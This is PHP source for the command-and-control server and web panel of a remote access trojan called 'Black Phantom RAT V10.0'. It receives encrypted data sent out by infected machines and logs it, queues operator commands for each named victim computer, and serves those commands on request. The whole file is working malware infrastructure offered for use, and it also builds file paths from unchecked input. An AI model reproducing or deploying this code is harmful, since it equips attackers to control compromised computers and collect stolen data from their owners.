<?php
// C2 Server Gateway - Black Phantom RAT V10.0
$password = "your_secret_password"; // Change this!
$encryption_key = "0123456789ABCDEF0123456789ABCDEF"; // 32 chars

// Decrypt function
function decrypt($data, $key) {
    $decoded = base64_decode($data);
    $iv = substr($decoded, 0, 16);
    $encrypted = substr($decoded, 16);
    return openssl_decrypt($encrypted, 'aes-256-cbc', $key, 0, $iv);
}

// Encrypt function
function encrypt($data, $key) {
    $iv = openssl_random_pseudo_bytes(16);
    $encrypted = openssl_encrypt($data, 'aes-256-cbc', $key, 0, $iv);
    return base64_encode($iv . $encrypted);
}

// Check if request is from bot
if(isset($_GET['data'])) {
    $data = decrypt($_GET['data'], $encryption_key);
    file_put_contents("logs/" . date("Y-m-d") . ".txt", date("H:i:s") . " - " . $data . "\n", FILE_APPEND);
    echo encrypt("OK", $encryption_key);
}

// Check for command request
if(isset($_GET['getcmd'])) {
    $computer = $_GET['getcmd'];
    $cmd_file = "commands/" . $computer . ".txt";
    if(file_exists($cmd_file)) {
        $cmd = file_get_contents($cmd_file);
        unlink($cmd_file);
        echo encrypt($cmd, $encryption_key);
    } else {
        echo encrypt("NO_CMD", $encryption_key);
    }
}

// Web interface to send commands
if($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['cmd'])) {
    $computer = $_POST['computer'];
    $cmd = $_POST['cmd'];
    file_put_contents("commands/" . $computer . ".txt", $cmd);
    echo "Command sent to " . $computer;
}
?>

<!DOCTYPE html>
<html>
<head><title>C2 Panel</title></head>
<body>
<h1>Black Phantom RAT V10.0 - C2 Panel</h1>
<form method="post">
Computer Name: <input type="text" name="computer" required><br>
Command: <input type="text" name="cmd" size="50" required><br>
<input type="submit" value="Send Command">
</form>
</body>
</html>